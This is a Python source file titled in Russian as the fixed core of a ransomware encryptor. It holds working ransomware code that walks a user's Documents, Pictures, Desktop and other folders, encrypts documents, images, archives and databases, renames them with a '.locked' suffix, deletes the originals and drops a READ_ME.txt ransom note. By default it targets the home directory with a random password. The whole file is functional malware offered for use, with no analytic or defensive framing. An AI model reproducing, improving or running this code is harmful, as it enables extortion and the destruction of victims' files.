# core.py — ядро шифровальщика (исправлено)

import os
import sys
import base64
import secrets
import threading
from pathlib import Path
from cryptography.fernet import Fernet, InvalidToken
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

TARGET_EXTENSIONS = (
    ".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx",
    ".jpg", ".jpeg", ".png", ".zip", ".rar", ".7z",
    ".sql", ".db", ".csv", ".ppt", ".pptx", ".mp4",
)
SKIP_DIRS = {
    "Windows", "Program Files", "Program Files (x86)",
    "ProgramData", "$Recycle.Bin", "System Volume Information",
    "AppData", "node_modules", ".git", "__pycache__",
    "dist", "build", ".venv", "venv",
}
RANSOM_NOTE = "READ_ME.txt"
NOTE_TEXT = (
    "Your files have been encrypted.\n"
    "Contact: your-email@example.com\n"
    "Key ID: {key_id}\n"
)
MAX_THREADS = 8
JOIN_TIMEOUT = 300


def derive_key(password: str, salt: bytes) -> bytes:
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=200_000,
    )
    return base64.urlsafe_b64encode(kdf.derive(password.encode()))


def gen_key_id() -> str:
    return secrets.token_hex(8)


def is_target(path: Path) -> bool:
    return path.suffix.lower() in TARGET_EXTENSIONS


def should_skip(path: Path) -> bool:
    return bool(set(path.parts) & SKIP_DIRS)


def encrypt_file(path: Path, cipher: Fernet) -> bool:
    tmp = path.with_suffix(path.suffix + ".tmp")
    try:
        data = path.read_bytes()
        enc = cipher.encrypt(data)
        tmp.write_bytes(enc)
        os.replace(tmp, path.with_suffix(path.suffix + ".locked"))
        path.unlink(missing_ok=True)
        return True
    except Exception:
        try:
            tmp.unlink(missing_ok=True)
        except Exception:
            pass
        return False


def decrypt_file(path: Path, cipher: Fernet) -> bool:
    tmp = path.with_suffix(path.suffix + ".tmp")
    try:
        data = path.read_bytes()
        dec = cipher.decrypt(data)
        target = Path(str(path)[:-len(".locked")])
        tmp.write_bytes(dec)
        os.replace(tmp, target)
        path.unlink(missing_ok=True)
        return True
    except InvalidToken:
        return False
    except Exception:
        try:
            tmp.unlink(missing_ok=True)
        except Exception:
            pass
        return False


def walk_and_encrypt(root: str, cipher: Fernet, stop_event: threading.Event):
    for dirpath, dirnames, filenames in os.walk(root):
        if stop_event.is_set():
            return
        dirnames[:] = [d for d in dirnames if d not in SKIP_DIRS]
        for name in filenames:
            p = Path(dirpath) / name
            if should_skip(p) or not is_target(p):
                continue
            encrypt_file(p, cipher)


def walk_and_decrypt(root: str, cipher: Fernet, stop_event: threading.Event):
    for dirpath, dirnames, filenames in os.walk(root):
        if stop_event.is_set():
            return
        dirnames[:] = [d for d in dirnames if d not in SKIP_DIRS]
        for name in filenames:
            if not name.endswith(".locked"):
                continue
            p = Path(dirpath) / name
            decrypt_file(p, cipher)


def drop_note(root: str, key_id: str):
    note = Path(root) / RANSOM_NOTE
    try:
        note.write_text(NOTE_TEXT.format(key_id=key_id), encoding="utf-8")
    except Exception:
        pass


def _spawn(root: str, cipher: Fernet, stop: threading.Event, worker):
    threads = []
    for sub in ("Documents", "Pictures", "Desktop", "Downloads", "Music", "Videos"):
        target = Path(root) / sub
        if target.exists():
            t = threading.Thread(
                target=worker,
                args=(str(target), cipher, stop),
                daemon=True,
            )
            t.start()
            threads.append(t)
            if len(threads) >= MAX_THREADS:
                break
    for t in threads:
        t.join(timeout=JOIN_TIMEOUT)
    stop.set()


def run_encryption(root: str, password: str) -> dict:
    salt = secrets.token_bytes(16)
    key = derive_key(password, salt)
    cipher = Fernet(key)
    key_id = gen_key_id()
    stop = threading.Event()
    _spawn(root, cipher, stop, walk_and_encrypt)
    drop_note(root, key_id)
    return {
        "key_id": key_id,
        "password": password,
        "salt": salt.hex(),
    }


def run_decryption(root: str, password: str, salt_hex: str) -> bool:
    try:
        salt = bytes.fromhex(salt_hex)
    except ValueError:
        return False
    key = derive_key(password, salt)
    cipher = Fernet(key)
    stop = threading.Event()
    _spawn(root, cipher, stop, walk_and_decrypt)
    note = Path(root) / RANSOM_NOTE
    try:
        note.unlink(missing_ok=True)
    except Exception:
        pass
    return True


if __name__ == "__main__":
    sample_root = sys.argv[1] if len(sys.argv) > 1 else os.path.expanduser("~")
    pw = sys.argv[2] if len(sys.argv) > 2 else secrets.token_urlsafe(32)
    meta = run_encryption(sample_root, pw)
    print(f"[core] done. {meta}")
